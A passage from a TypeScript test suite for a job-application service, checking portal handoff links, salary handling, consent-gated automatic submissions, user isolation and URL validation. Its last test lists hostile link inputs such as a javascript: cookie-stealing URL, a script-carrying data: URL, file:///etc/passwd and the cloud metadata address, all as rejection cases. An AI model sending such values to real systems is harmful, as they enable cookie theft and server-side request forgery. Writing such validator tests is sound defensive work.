    const dubaiOnly = located.find((item) => item.job.city === 'Dubai' && item.job.locationText === 'Dubai');
    if (dubaiOnly !== undefined) expect(dubaiOnly.match.signals.location.score).toBeLessThan(1);

    // The saved preferences did not change: the controls belong to the run.
    const preferences = await ok<PreferencesDocument>(get(user, routes.preferencesGet.path));
    expect(preferences.data.targetTitles).toEqual(['IT Support Engineer', 'Network Engineer']);
  });

  it('recovers when the source answers again', async () => {
    t.servers.feeds.control.healBoard('lever', 'umbrella-offline');
    try {
      // Past the back-off of the failed board.
      t.clock.advance(10 * MINUTE);
      const healed = await startSearch(user);
      expect(healed.status).toBe('completed');
      expect(healed.coverage.every((board) => board.state === 'fresh')).toBe(true);
    } finally {
      t.servers.feeds.control.restore();
    }
  });

  it('shows the four restricted portals as links only: correct addresses, nothing read or sent', async () => {
    const before = externalRequests();
    const queued = await ctx.db.select({ id: jobs.id }).from(jobs).where(eq(jobs.status, 'queued'));

    const { portals } = await ok<PortalList>(get(user, routes.portalsList.path));
    expect(portals.map((portal) => portal.id)).toEqual([...PORTAL_IDS]);
    const domains: Record<string, string> = {
      linkedin: 'linkedin.com',
      indeed: 'indeed.com',
      naukri: 'naukri.com',
      naukrigulf: 'naukrigulf.com',
    };
    for (const portal of portals) {
      expect(portal.mode).toBe('handoff_only');
      // A candidate with target roles gets a prepared search link as well as the home page.
      const searchUrl = portal.searchUrl ?? '';
      expect(searchUrl).not.toBe('');
      for (const link of [portal.homeUrl, searchUrl]) {
        const url = new URL(link);
        expect(url.protocol).toBe('https:');
        expect(url.username + url.password).toBe('');
        const domain = domains[portal.id] ?? '';
        expect(url.hostname === domain || url.hostname.endsWith(`.${domain}`), link).toBe(true);
      }
      // The search link carries the candidate's first target role and location, nothing else of theirs.
      expect(decodeURIComponent(searchUrl).toLowerCase().replaceAll(/[+-]/g, ' ')).toContain(
        'it support engineer',
      );
      expect(searchUrl).not.toMatch(/asha|verma|example\.com|98765/i);
      expect(portal.instructions.length).toBeGreaterThan(0);
      expect(portal.policyNote.length).toBeGreaterThan(0);
      // No adapter exists for a portal: nothing could discover, read or submit there.
      expect(ctx.providers.list().some((adapter) => (adapter.id as string) === portal.id)).toBe(false);
    }

    // A job the candidate copies from a portal is stored as text. Nothing is fetched.
    const job = await ok<JobDetail>(
      send(
        user,
        'POST',
        routes.jobImportManual.path,
        {
          url: 'https://www.linkedin.com/jobs/view/4012345678/',
          title: 'Network Engineer',
          company: 'Initech',
          portal: 'linkedin',
        },
        idempotencyKey(),
      ),
      201,
    );
    expect(job.sourceKind).toBe('manual');
    expect(job.autoEligibility.eligible).toBe(false);

    expect(externalRequests()).toEqual(before);
    expect(await ctx.db.select({ id: jobs.id }).from(jobs).where(eq(jobs.status, 'queued'))).toEqual(queued);
    const adapters = ctx.providers.list().map((adapter) => adapter.id);
    expect(adapters.sort()).toEqual(['ashby', 'greenhouse', 'lever', 'sample_employer']);
  });
});

// ---------------------------------------------------------------------------------------------
describe('criterion 3: manual handoff, and pay answers that are never guessed', () => {
  let user: Candidate;

  beforeAll(async () => {
    user = await newCandidate();
    await refreshSampleBoard();
  });

  it('hands off an external application with the reviewed answers ready to copy, then records the report', async () => {
    const before = externalRequests();
    const job = await ok<JobDetail>(
      send(
        user,
        'POST',
        routes.jobImportManual.path,
        {
          url: 'https://www.naukrigulf.com/it-support-engineer-jobs-in-dubai-in-initech-4-to-8-years-jid-123456',
          title: 'IT Support Engineer',
          company: 'Initech',
          locationText: 'Dubai, UAE',
        },
        idempotencyKey(),
      ),
      201,
    );
    const application = await createApplicationFor(user, job.id);

    // The draft is the copy sheet: expected fields with the approved values, and the CV to attach.
    const draft = await prepare(user, application.id);
    expect(draft.draft).toMatchObject({ fieldsSource: 'generic', formRevision: null });
    expect(answerTo(draft, 'generic_full_name')).toMatchObject({ status: 'resolved', value: 'Asha Verma' });
    const copied = (draft.draft?.answers ?? []).flatMap((item) =>
      item.status === 'resolved' ? [item.value] : [],
    );
    expect(copied).toEqual(
      expect.arrayContaining(['Asha Verma', 'asha.verma@example.com', '+91 98765 43210']),
    );
    expect(draft.draft?.cv).toMatchObject({ resumeId: user.cvId, filename: 'asha-verma-single-column.pdf' });
    // An external application can never be sent for the candidate.
    expect(draft.autoEligibility.eligible).toBe(false);

    const handoff = await ok<Handoff>(send(user, 'POST', `/v1/applications/${application.id}/handoff`));
    expect(handoff).toMatchObject({ hostname: 'www.naukrigulf.com', portal: 'naukrigulf', idn: false });
    expect(new URL(handoff.url).hostname).toBe('www.naukrigulf.com');
    // Opening the page is not applying.
    expect((await detail(user, application.id)).status).toBe(draft.status);

    const reported = await ok<Application>(
      send(user, 'POST', `/v1/applications/${application.id}/manual-report`, undefined, idempotencyKey()),
    );
    expect(reported).toMatchObject({
      status: 'submitted_manual',
      bucket: 'manually_reported',
      mode: 'manual',
      submittedAt: null,
    });
    expect(reported.manualReportedAt).not.toBeNull();
    // The candidate's word is not an employer's confirmation: no receipt exists or is shown.
    expect((await get(user, `/v1/applications/${application.id}/receipt`)).statusCode).toBe(404);
    expect((await detail(user, application.id)).receipt).toBeNull();
    const counters = await ok<Counters>(get(user, routes.countersGet.path));
    expect(counters.applications).toMatchObject({ manuallyReported: 1, confirmedSubmitted: 0 });

    // The whole exchange happened without one request to any outside service.
    expect(externalRequests()).toEqual(before);
  });

  it('reuses the AED monthly figure only where the question asks for exactly that', async () => {
    // se-1002 asks for the expected salary in AED per month, gross, base: the saved answer fits.
    const fits = await prepare(user, (await createApplicationFor(user, jobId('se-1002'))).id);
    expect(fits.status).toBe('draft_ready');
    expect(answerTo(fits, 'expected_salary')).toMatchObject({
      status: 'resolved',
      value: 10_000,
      conversion: null,
    });

    // se-1004 asks for INR per year in lakh: another currency, another period. No conversion is offered.
    const inr = await prepare(user, (await createApplicationFor(user, jobId('se-1004'))).id);
    expect(inr).toMatchObject({
      status: 'needs_review',
      statusReason: 'currency_mismatch',
      bucket: 'needs_review',
    });
    const expected = answerTo(inr, 'expected_ctc_lpa');
    expect(expected).toMatchObject({ status: 'needs_review', reason: 'currency_mismatch', suggestion: null });
    expect(JSON.stringify(expected)).not.toMatch(/10[,.]?000|120[,.]?000|\b1\.2\b/);

    // se-1006 asks for a salary without saying gross or net: the figure is not assumed to fit.
    const vague = await prepare(user, (await createApplicationFor(user, jobId('se-1006'))).id);
    expect(vague).toMatchObject({ status: 'needs_review', statusReason: 'basis_unspecified' });
    expect(openQuestions(vague)).toEqual([{ id: 'expected_salary', reason: 'basis_unspecified' }]);
    expect(vague.autoEligibility.eligible).toBe(false);
  });

  it('sends sensitive questions and unknown required answers to review', async () => {
    // se-1001: the sponsorship attestation and the accuracy declaration need a per-job confirmation,
    // although a sponsorship answer is saved.
    const sensitive = await prepare(user, (await createApplicationFor(user, jobId('se-1001'))).id);
    expect(sensitive).toMatchObject({
      status: 'needs_review',
      statusReason: 'sensitive_confirmation_required',
    });
    expect(openQuestions(sensitive)).toEqual([
      { id: 'sponsorship_required', reason: 'sensitive_confirmation_required' },
      { id: 'accuracy_declaration', reason: 'sensitive_confirmation_required' },
    ]);
    // A sensitive answer is for this application only: it cannot be saved for reuse.
    const reuse = await send(
      user,
      'PUT',
      `/v1/applications/${sensitive.id}/draft/answers/sponsorship_required`,
      {
        value: 'yes',
        saveForReuse: { reusePermission: 'always' },
      },
    );
    expect(errorOf(reuse)).toMatchObject({
      code: 'validation_failed',
      details: { reason: 'sensitive_not_reusable' },
    });
    expect(openQuestions(await detail(user, sensitive.id))).toHaveLength(2);

    // se-1003: years of Crestron. Total experience and Fortinet are saved; neither answers this.
    const unknown = await prepare(user, (await createApplicationFor(user, jobId('se-1003'))).id);
    expect(unknown).toMatchObject({ status: 'needs_review', statusReason: 'missing_answer' });
    expect(answerTo(unknown, 'crestron_years')).toMatchObject({
      status: 'needs_review',
      reason: 'missing_answer',
      suggestion: null,
    });

    // None of the three can enter an automatic run.
    const run = await startRun(user, [sensitive.id, unknown.id]);
    expect(run.statusCode).toBe(409);
    expect(employer().stats().totalPosts).toBe(0);
  });

  it('compares the current salary in INR per year, and lets it be withheld without inventing one', async () => {
    const applicationId = (
      await ok<{ items: Application[] }>(get(user, '/v1/applications?limit=100'))
    ).items.find((item) => item.jobId === jobId('se-1004'))?.id;
    if (applicationId === undefined) throw new Error('the se-1004 application is missing');

    // Withheld (the standard answer): the optional current-pay question is simply not sent.
    const withheld = await detail(user, applicationId);
    expect(answerTo(withheld, 'current_ctc_lpa')).toEqual({
      questionId: 'current_ctc_lpa',
      status: 'omitted',
    });

    // The candidate now states it: INR 14 lakh a year, gross, total. That is what the question asks.
    await ok(
      send(user, 'PUT', routes.answerPut.path, {
        key: 'compensation.current',
        scope: {},
        state: 'answered',
        value: {
          money: {
            type: 'amount',
            amount: 1_400_000,
            currency: 'INR',
            period: 'year',
            basis: 'gross',
            component: 'total',
          },
          allowPeriodConversion: false,
        },
        reusePermission: 'always',
        expiresAt: null,
      }),
    );
    const stated = await prepare(user, applicationId);
    expect(answerTo(stated, 'current_ctc_lpa')).toMatchObject({ status: 'resolved', value: 14 });
    // The expected figure is still AED per month: stating the current pay in INR does not turn it
    // into an expected pay in INR.
    expect(answerTo(stated, 'expected_ctc_lpa')).toMatchObject({
      status: 'needs_review',
      reason: 'currency_mismatch',
    });
    expect(stated.status).toBe('needs_review');

    // Withheld again: the figure disappears from the draft; nothing is put in its place.
    await ok(
      send(user, 'PUT', routes.answerPut.path, {
        key: 'compensation.current',
        scope: {},
        state: 'prefer_not_to_say',
        value: null,
        reusePermission: 'always',
        expiresAt: null,
      }),
    );
    const again = await prepare(user, applicationId);
    expect(answerTo(again, 'current_ctc_lpa')).toEqual({ questionId: 'current_ctc_lpa', status: 'omitted' });
    expect(JSON.stringify(again.draft?.answers)).not.toMatch(/1[,.]?400[,.]?000|\b14\b/);

    // Answering the expected figure for this application only makes the draft ready, still without current pay.
    const ready = await ok<ApplicationDetail>(
      send(user, 'PUT', `/v1/applications/${applicationId}/draft/answers/expected_ctc_lpa`, { value: 18 }),
    );
    expect(ready.status).toBe('draft_ready');
    expect(answerTo(ready, 'current_ctc_lpa').status).toBe('omitted');
    const saved = await ok<AnswerList>(get(user, routes.answersList.path));
    expect(
      saved.items.filter((item) => item.key === 'compensation.expected').map((item) => item.scope),
    ).toEqual([{ country: 'AE' }]);
  });
});

// ---------------------------------------------------------------------------------------------
describe('criterion 4: automatic applications to the owned sample employer', () => {
  beforeEach(async () => {
    // Earlier tests moved the clock: the postings must have been seen recently again.
    await refreshSampleBoard();
    employer().reset();
  });

  afterEach(async () => {
    crashAt = null;
    employer().reset();
    await ctx.db.delete(jobs).where(inArray(jobs.kind, [...PIPELINE, 'maintenance.sweep']));
  });

  it('needs an explicit approval, then sends once: one receipt, one item left for manual review', async () => {
    const user = await newCandidate();
    const ready = await prepared(user, 'se-1002');
    const sensitive = await prepared(user, 'se-1001', 'needs_review');

    // No run without the acknowledgement of the consent text that is current.
    const body = startBody(user, [ready, sensitive]);
    for (const [consent, status, code] of [
      [undefined, 400, 'validation_failed'],
      [{ textVersion: AUTO_RUN_CONSENT.textVersion, acknowledged: false }, 400, 'validation_failed'],
      [{ textVersion: 'an-older-text', acknowledged: true }, 409, 'consent_required'],
    ] as const) {
      const refused = await send(
        user,
        'POST',
        routes.autoRunStart.path,
        { ...body, consent },
        idempotencyKey(),
      );
      expect(refused.statusCode).toBe(status);
      expect(errorOf(refused).code).toBe(code);
    }
    expect((await ok<{ run: AutoRun | null }>(get(user, routes.autoRunCurrent.path))).run).toBeNull();

    const run = await started(user, [ready, sensitive]);
    // Only what is ready is queued; the consent receipt covers exactly that.
    expect(run.items.map((item) => item.applicationId)).toEqual([ready]);
    const [consent] = await ctx.db
      .select()
      .from(consentReceipts)
      .where(eq(consentReceipts.userId, user.userId));
    expect(consent).toMatchObject({
      kind: 'auto_run',
      textVersion: AUTO_RUN_CONSENT.textVersion,
      revokedAt: null,
    });

    await drain();

    expect(await statusOf(user, ready)).toEqual(['submitted', null]);
    const receipt = await ok<Receipt>(get(user, `/v1/applications/${ready}/receipt`));
    expect(receipt).toMatchObject({ provider: 'sample_employer', tenant: TENANT, reconciled: false });
    expect(receipt.providerReceiptId.length).toBeGreaterThan(0);
    // The receipt names the CV that was sent by its digest: the real fixture file, byte for byte.
    const [cv] = await ctx.db.select().from(cvAssets).where(eq(cvAssets.id, user.cvId));
    expect(receipt.summary).toMatchObject({
      sourceJobId: 'se-1002',
      cvAssetId: user.cvId,
      cvSha256: cv?.sha256,
    });
    expect(cv?.sha256).toBe(
      createHash('sha256').update(readCvFixture('asha-verma-single-column.pdf')).digest('hex'),
    );
    // No answer value or contact detail is kept with it.
    expect(JSON.stringify(receipt)).not.toMatch(/asha|98765|10[,.]?000/i);
    expect(await receiptsOf(ready)).toHaveLength(1);

    // The other one is exactly where the candidate left it, and was never sent.
    expect(await statusOf(user, sensitive)).toEqual(['needs_review', 'sensitive_confirmation_required']);
    expect(await attemptsOf(sensitive)).toEqual([]);
    expect(employer().stats()).toMatchObject({ totalPosts: 1, acceptedTotal: 1 });
    expect(acceptedFor(user, 'se-1002')).toBe(1);
    expect(acceptedFor(user, 'se-1001')).toBe(0);
    expect(await runOf(user, run.id)).toMatchObject({ status: 'completed', sentCount: 1 });

    const counters = await ok<Counters>(get(user, routes.countersGet.path));
    expect(counters.applications).toMatchObject({
      confirmedSubmitted: 1,
      needsReview: 1,
      manuallyReported: 0,
    });
  });

  it('blocks duplicates: the same job is never sent twice, by replay, by a new run or by hand', async () => {
    const user = await newCandidate();
    const a = await prepared(user, 'se-1002');
    const run = await started(user, [a]);
    await drain();
    expect((await statusOf(user, a))[0]).toBe('submitted');
    const [attempt] = await attemptsOf(a);

    // The jobs again (an expired lease, an operator's replay).
    for (let round = 0; round < 3; round += 1) {
      await ctx.queue.enqueue(ctx.db, {
        kind: 'application.submit',
        payload: { applicationId: a, runId: run.id },
      });
      await ctx.queue.enqueue(ctx.db, {
        kind: 'application.reconcile',
        payload: { attemptId: attempt?.id ?? '' },
      });
    }
    await drain();
    expect(employer().stats()).toMatchObject({ totalPosts: 1, acceptedTotal: 1, replays: 0 });
    expect(await attemptsOf(a)).toHaveLength(1);
    expect(await receiptsOf(a)).toHaveLength(1);

    // One application per candidate and job: asking again returns the same one.
    expect((await createApplicationFor(user, jobId('se-1002'))).id).toBe(a);
    // It cannot enter another run, be prepared again or be reported by hand on top.
    expect((await startRun(user, [a])).statusCode).toBe(409);
    expect(errorOf(await send(user, 'POST', `/v1/applications/${a}/draft`, {})).code).toBe(
      'invalid_transition',
    );
    const manual = await send(
      user,
      'POST',
      `/v1/applications/${a}/manual-report`,
      undefined,
      idempotencyKey(),
    );
    expect(errorOf(manual).code).toBe('invalid_transition');
    expect(acceptedFor(user, 'se-1002')).toBe(1);
  });

  it('enforces the caps', async () => {
    const user = await newCandidate();
    const a = await prepared(user, 'se-1002');
    const b = await prepared(user, 'se-1007');
    const c = await prepared(user, 'se-1009');

    // The candidate may ask for more than the operator allows: the run is clamped.
    const clamped = await started(user, [a], { perRunCap: 50, perDayCap: 200 });
    expect(clamped.caps).toEqual({
      perRun: ctx.config.limits.autoApplyMaxPerRun,
      perDay: ctx.config.limits.autoApplyMaxPerDay,
    });
    await drain();
    expect(await runOf(user, clamped.id)).toMatchObject({ status: 'completed', sentCount: 1 });

    // One unit for two items: one is sent, the other goes back to the candidate unsent.
    const run = await started(user, [b, c], { perRunCap: 1, perDayCap: 5 });
    await drain();
    const statuses = [await statusOf(user, b), await statusOf(user, c)];
    expect(statuses.map(([status]) => status).sort()).toEqual(['draft_ready', 'submitted']);
    expect(statuses.find(([status]) => status === 'draft_ready')).toEqual(['draft_ready', 'cap_exceeded']);
    expect(await runOf(user, run.id)).toMatchObject({ status: 'completed', sentCount: 1 });
    expect(await runEventTypes(user, run.id)).toContain('run_cap_reached');
    expect(employer().stats()).toMatchObject({ totalPosts: 2, acceptedTotal: 2 });

    // The day is counted across runs: with a daily limit of 2, both units are used up.
    const left = statuses[0]?.[0] === 'draft_ready' ? b : c;
    const third = await started(user, [left], {
      perRunCap: 5,
      perDayCap: 2,
      expiresAt: new Date(ctx.clock.now().getTime() + HOUR).toISOString(),
    });
    await drain(30 * MINUTE);
    const [status, reason] = await statusOf(user, left);
    expect([status, reason]).toEqual(['draft_ready', 'cap_exceeded']);
    expect((await runOf(user, third.id)).sentCount).toBe(0);
    expect(employer().stats().totalPosts).toBe(2);
  });

  it('stops pending work on Pause and on Stop', async () => {
    const user = await newCandidate();
    const a = await prepared(user, 'se-1002');
    const b = await prepared(user, 'se-1007');
    const run = await started(user, [a, b]);

    expect((await ok<AutoRun>(send(user, 'POST', `/v1/auto-runs/${run.id}/pause`))).status).toBe('paused');
    await drain();
    // The queued jobs ran and sent nothing.
    expect(employer().stats().totalPosts).toBe(0);
    expect(await statusOf(user, a)).toEqual(['queued', null]);
    expect(await attemptsOf(a)).toEqual([]);

    // Resume, let exactly one go out, then Stop: the other one is released unsent.
    expect((await ok<AutoRun>(send(user, 'POST', `/v1/auto-runs/${run.id}/resume`))).status).toBe('active');
    expect(await runOneJob(ctx, { kinds: ['application.submit'], handlers })).toBe(true);
    expect(employer().stats().totalPosts).toBe(1);
    const stopped = await ok<AutoRun>(send(user, 'POST', `/v1/auto-runs/${run.id}/stop`));
    expect(stopped.status).toBe('stopped');
    expect(stopped.counts).toMatchObject({ done: 1, cancelled: 1, pending: 0, inFlight: 0 });

    await drain();
    expect(employer().stats()).toMatchObject({ totalPosts: 1, acceptedTotal: 1 });
    const statuses = [await statusOf(user, a), await statusOf(user, b)];
    expect(statuses.map(([status]) => status).sort()).toEqual(['draft_ready', 'submitted']);
    expect(statuses.find(([status]) => status === 'draft_ready')).toEqual(['draft_ready', 'run_stopped']);
    // The consent ends with the run; a stopped run cannot be resumed.
    const [consent] = await ctx.db
      .select()
      .from(consentReceipts)
      .where(eq(consentReceipts.userId, user.userId));
    expect(consent?.revokedAt).not.toBeNull();
    expect(errorOf(await send(user, 'POST', `/v1/auto-runs/${run.id}/resume`)).code).toBe('run_not_active');
  });

  it('survives a queue restart at every point without sending twice', async () => {
    for (const stage of ['prepared', 'sending', 'sent'] as const) {
      employer().reset();
      const user = await newCandidate();
      const a = await prepared(user, 'se-1002');
      const run = await started(user, [a]);

      // The worker dies at this point of the pipeline; its job is picked up again later.
      crashAt = stage;
      await runDue();
      expect(await statusOf(user, a), stage).toEqual(['submitting', null]);
      expect(employer().stats().totalPosts, stage).toBe(stage === 'sent' ? 1 : 0);
      expect(await receiptsOf(a), stage).toEqual([]);

      await drain();

      expect((await statusOf(user, a))[0], stage).toBe('submitted');
      expect(employer().stats(), stage).toMatchObject({ totalPosts: 1, acceptedTotal: 1, replays: 0 });
      expect(acceptedFor(user, 'se-1002'), stage).toBe(1);
      expect(await receiptsOf(a), stage).toHaveLength(1);
      const attempts = await attemptsOf(a);
      // Every attempt of one application carries the same key.
      expect(new Set(attempts.map((attempt) => attempt.idempotencyKey)).size, stage).toBe(1);
      expect(
        attempts.filter((attempt) => attempt.status === 'accepted'),
        stage,
      ).toHaveLength(1);
      expect(await runOf(user, run.id), stage).toMatchObject({ status: 'completed', sentCount: 1 });
    }
  });

  it('timeout after the employer accepted: recovered with exactly one acceptance', async () => {
    const user = await newCandidate();
    const a = await prepared(user, 'se-1002');
    const run = await started(user, [a]);

    employer().failNext('timeout_after_accept');
    expect(await runOneJob(ctx, { kinds: ['application.submit'], handlers })).toBe(true);
    // The answer never arrived: the outcome is unknown, so nothing is sent again. Only a lookup is scheduled.
    expect(await statusOf(user, a)).toEqual(['submitting', null]);
    expect((await detail(user, a)).inFlight).toBe(true);
    expect((await attemptsOf(a)).map((attempt) => attempt.status)).toEqual(['unknown']);
    expect((await pipelineJobs()).map((job) => job.kind)).toEqual(['application.reconcile']);

    await drain();

    expect((await statusOf(user, a))[0]).toBe('submitted');
    expect(employer().stats()).toMatchObject({ totalPosts: 1, acceptedTotal: 1, replays: 0 });
    expect(acceptedFor(user, 'se-1002')).toBe(1);
    const receipts = await receiptsOf(a);
    expect(receipts).toHaveLength(1);
    expect(receipts[0]).toMatchObject({ reconciled: true });
    expect((await attemptsOf(a)).map((attempt) => attempt.status)).toEqual(['accepted']);
    expect(await runOf(user, run.id)).toMatchObject({ status: 'completed', sentCount: 1 });
  });

  it('a form that changed after the review is not sent', async () => {
    const user = await newCandidate();
    const a = await prepared(user, 'se-1002');
    const run = await started(user, [a]);
    expect(employer().setFormRevision('se-1002', 'rev-changed-after-review')).toBe(true);

    await drain();

    expect(await statusOf(user, a)).toEqual(['needs_review', 'form_changed']);
    expect(await attemptsOf(a)).toEqual([]);
    expect(employer().stats().totalPosts).toBe(0);
    expect(await runOf(user, run.id)).toMatchObject({
      status: 'completed',
      sentCount: 0,
      counts: { review: 1 },
    });
  });

  it('a grant revoked after the start stops the send, and no new run starts without it', async () => {
    const user = await newCandidate();
    const a = await prepared(user, 'se-1002');
    const b = await prepared(user, 'se-1007');
    const run = await started(user, [a]);
    await setGrant('submit', true);
    try {
      await drain();
      expect(await statusOf(user, a)).toEqual(['needs_review', 'grant_revoked']);
      expect(await runOf(user, run.id)).toMatchObject({ status: 'completed', counts: { review: 1 } });
      const refused = await startRun(user, [b]);
      expect(refused.statusCode).toBe(403);
      expect(errorOf(refused).code).toBe('grant_revoked');
    } finally {
      await setGrant('submit', false);
    }
    expect(employer().stats().totalPosts).toBe(0);
    expect(await attemptsOf(a)).toEqual([]);
  });

  it('an ambiguous result without a receipt is never retried: it waits for the candidate', async () => {
    const user = await newCandidate();
    const a = await prepared(user, 'se-1002');
    const run = await started(user, [a]);

    // HTTP 200 without an acceptance signal, and the employer's lookup is down.
    employer().failNext('accept_without_signal');
    employer().disableReconcile();
    await drain();

    expect(await statusOf(user, a)).toEqual(['unknown_outcome', 'reconcile_unavailable']);
    expect(await receiptsOf(a)).toEqual([]);
    expect(employer().stats().totalPosts).toBe(1);
    expect(await detail(user, a)).toMatchObject({ bucket: 'needs_review', inFlight: true, receipt: null });
    expect((await runOf(user, run.id)).items[0]).toMatchObject({ state: 'review' });

    // Time passes and the maintenance sweep runs: it counts the case and sends nothing.
    t.clock.advance(2 * HOUR);
    t.logger.clear();
    await ctx.queue.enqueue(ctx.db, { kind: 'maintenance.sweep', payload: {} });
    expect(await runJobsUntilIdle(ctx, { kinds: ['maintenance.sweep'] })).toBe(1);
    const summary = t.logger.entries.find((entry) => entry.message === 'maintenance sweep finished');
    expect(summary?.fields['unknownOutcomes']).toBeGreaterThanOrEqual(1);
    expect(summary?.fields['attemptsRecovered']).toBe(0);
    await drain();
    expect(employer().stats().totalPosts).toBe(1);
    expect((await attemptsOf(a)).map((attempt) => attempt.attemptNo)).toEqual([1]);
    expect((await startRun(user, [a])).statusCode).toBe(409);

    // The candidate settles it by hand; that is recorded as their report, not as a confirmation.
    const settled = await ok<Application>(
      send(user, 'POST', `/v1/applications/${a}/reconcile`, { resolution: 'confirmed_received' }),
    );
    expect(settled.status).toBe('submitted_manual');
    expect(await receiptsOf(a)).toEqual([]);
  });

  it('a run nobody resumed expires with the sweep, and its items return unsent', async () => {
    const user = await newCandidate();
    const a = await prepared(user, 'se-1002');
    const run = await started(user, [a], {
      expiresAt: new Date(ctx.clock.now().getTime() + HOUR).toISOString(),
    });
    await ok<AutoRun>(send(user, 'POST', `/v1/auto-runs/${run.id}/pause`));
    await drain();

    t.clock.advance(2 * HOUR);
    await ctx.queue.enqueue(ctx.db, { kind: 'maintenance.sweep', payload: {} });
    expect(await runJobsUntilIdle(ctx, { kinds: ['maintenance.sweep'] })).toBe(1);

    expect((await runOf(user, run.id)).status).toBe('expired');
    expect(await statusOf(user, a)).toEqual(['draft_ready', 'run_expired']);
    expect(errorOf(await send(user, 'POST', `/v1/auto-runs/${run.id}/resume`)).code).toBe('consent_expired');
    await drain();
    expect(employer().stats().totalPosts).toBe(0);
    expect(await attemptsOf(a)).toEqual([]);
  });
});

// ---------------------------------------------------------------------------------------------
describe('criterion 5: access, isolation and fail-closed configuration', () => {
  it('refuses every session route without a session', async () => {
    const sessionRoutes = ROUTE_LIST.filter((route) => route.auth === 'session');
    expect(sessionRoutes.length).toBeGreaterThan(50);
    for (const route of sessionRoutes) {
      const anonymous = await app.inject({ method: route.method, url: concretePath(route) });
      expect(anonymous.statusCode, route.id).toBe(401);
      expect(errorOf(anonymous).code, route.id).toBe('unauthenticated');
      const forged = await app.inject({
        method: route.method,
        url: concretePath(route),
        headers: bearer('jaa_at_this-token-was-never-issued'),
      });
      expect(forged.statusCode, route.id).toBe(401);
    }
  });

  it("keeps one candidate's files and records out of another's reach", async () => {
    await refreshSampleBoard();
    employer().reset();
    const owner = await newCandidate();
    const other = await newCandidate();
    const search = await startSearch(owner);
    const application = await prepared(owner, 'se-1002');
    const run = await started(owner, [application]);
    await drain();
    const privateJob = await ok<JobDetail>(
      send(
        owner,
        'POST',
        routes.jobImportManual.path,
        { url: 'https://careers.initech.example/jobs/77', title: 'Network Engineer', company: 'Initech' },
        idempotencyKey(),
      ),
      201,
    );
    const extraction = await ok<ResumeExtraction>(get(owner, `/v1/resumes/${owner.cvId}/extraction`));

    // The owner can read all of it, the file included.
    const download = await get(owner, `/v1/resumes/${owner.cvId}/download`);
    expect(download.statusCode).toBe(200);
    expect(download.rawPayload.equals(Buffer.from(readCvFixture('asha-verma-single-column.pdf')))).toBe(true);
    expect(String(download.headers['content-disposition'])).toMatch(/^attachment/);

    const before = await ctx.db.select().from(applications).where(eq(applications.userId, owner.userId));
    const probes: [string, 'GET' | 'POST' | 'PUT' | 'DELETE', string, unknown?][] = [
      ['CV', 'GET', `/v1/resumes/${owner.cvId}`],
      ['CV file', 'GET', `/v1/resumes/${owner.cvId}/download`],
      ['CV proposal', 'GET', `/v1/resumes/${owner.cvId}/extraction`],
      ['CV select', 'POST', `/v1/resumes/${owner.cvId}/select`],
      ['CV delete', 'DELETE', `/v1/resumes/${owner.cvId}`],
      [
        'proposal apply',
        'POST',
        `/v1/profile/proposals/${extraction.extractionId}/apply`,
        { takeFields: [], addNewItems: true },
      ],
      ['search', 'GET', `/v1/searches/${search.id}`],
      ['search results', 'GET', `/v1/searches/${search.id}/results`],
      ['private job', 'GET', `/v1/jobs/${privateJob.id}`],
      ['application', 'GET', `/v1/applications/${application}`],
      ['application events', 'GET', `/v1/applications/${application}/events`],
      ['application receipt', 'GET', `/v1/applications/${application}/receipt`],
      ['application draft', 'POST', `/v1/applications/${application}/draft`, {}],
      ['application handoff', 'POST', `/v1/applications/${application}/handoff`],
      ['application skip', 'POST', `/v1/applications/${application}/skip`],
      ['run', 'GET', `/v1/auto-runs/${run.id}`],
      ['run events', 'GET', `/v1/auto-runs/${run.id}/events`],
      ['run stop', 'POST', `/v1/auto-runs/${run.id}/stop`],
    ];
    for (const [label, method, url, payload] of probes) {
      const response = method === 'GET' ? await get(other, url) : await send(other, method, url, payload);
      expect(response.statusCode, label).toBe(404);
      expect(errorOf(response).code, label).toBe('not_found');
    }
    // Starting something with the owner's ids fails the same way.
    const borrowed = await send(
      other,
      'POST',
      routes.applicationCreate.path,
      { jobId: privateJob.id },
      idempotencyKey(),
    );
    expect(borrowed.statusCode).toBe(404);
    const borrowedRun = await startRun(other, [application]);
    expect(borrowedRun.statusCode).toBe(404);
    // Their own application with the owner's CV: answered like a CV of theirs that is not usable,
    // which says nothing about whether the file exists.
    const own = await prepared(other, 'se-1007');
    const borrowedCv = await send(
      other,
      'POST',
      routes.autoRunStart.path,
      startBody({ ...other, cvId: owner.cvId }, [own]),
      idempotencyKey(),
    );
    expect(borrowedCv.statusCode).toBe(409);
    expect(errorOf(borrowedCv).code).toBe('cv_not_ready');
    expect(await ctx.db.select().from(autoRuns).where(eq(autoRuns.userId, other.userId))).toEqual([]);
    expect(employer().stats().totalPosts).toBe(1);

    // The other candidate's own lists hold nothing of the owner's.
    const lists = [
      await get(other, routes.resumeList.path),
      await get(other, '/v1/applications?limit=100'),
      await get(other, routes.searchLatest.path),
      await get(other, routes.autoRunCurrent.path),
      await get(other, routes.answersList.path),
    ];
    for (const response of lists) {
      expect(response.statusCode).toBe(200);
      for (const id of [owner.userId, owner.cvId, application, run.id, search.id, privateJob.id]) {
        expect(response.body).not.toContain(id);
      }
    }
    // And nothing of the owner's changed.
    expect(await ctx.db.select().from(applications).where(eq(applications.userId, owner.userId))).toEqual(
      before,
    );
    expect((await ok<Resume>(get(owner, `/v1/resumes/${owner.cvId}`))).isActive).toBe(true);
  });

  it('rejects dangerous links wherever a link comes in', async () => {
    const user = await newCandidate();
    const before = externalRequests();
    const dangerous = [
      'javascript:alert(document.cookie)',
      'data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==',
      'file:///etc/passwd',
      'ftp://careers.initech.example/jobs/1',
      'http://careers.initech.example/jobs/1',
      'https://localhost/jobs/1',
      'https://127.0.0.1/jobs/1',
      'https://169.254.169.254/latest/meta-data/',
      'https://10.0.0.5/jobs/1',
      'https://[::1]/jobs/1',
      'https://user:secret@careers.initech.example/jobs/1',
      'https://intranet.internal/jobs/1',
    ];
    for (const url of dangerous) {
      const response = await send(
        user,
        'POST',
        routes.jobImportManual.path,
        { url, title: 'Network Engineer', company: 'Initech' },
        idempotencyKey(),
      );
      expect(response.statusCode, url).toBe(422);
      expect(errorOf(response).code, url).toBe('url_rejected');
      expect(typeof errorOf(response).details?.['reason'], url).toBe('string');
      expect(errorOf(response).message.length, url).toBeGreaterThan(10);
    }
    expect(
      await ctx.db.select().from(canonicalJobs).where(eq(canonicalJobs.ownerUserId, user.userId)),
    ).toEqual([]);

    // A link that was fine when it was stored is judged again at the moment of the click.
